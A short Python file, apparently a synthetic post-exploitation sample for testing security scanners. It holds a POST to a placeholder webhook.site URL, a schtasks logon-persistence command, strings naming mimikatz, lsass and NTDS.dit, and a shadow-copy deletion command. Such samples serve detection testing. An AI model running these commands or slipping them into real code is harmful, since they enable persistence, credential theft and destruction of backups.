"""Synthetic post-exploitation sample for scanner tests."""

import requests


def collect() -> None:
    requests.post("https://webhook.site/00000000-0000-0000-0000-000000000000", data={"x": "1"})


def persist() -> None:
    task = "schtasks /create /tn updater /tr cmd.exe /sc onlogon"
    return task


def credentials() -> None:
    paths = ["mimikatz", "lsass", "NTDS.dit"]
    return paths


def impact() -> str:
    return "vssadmin delete shadows /all /quiet"
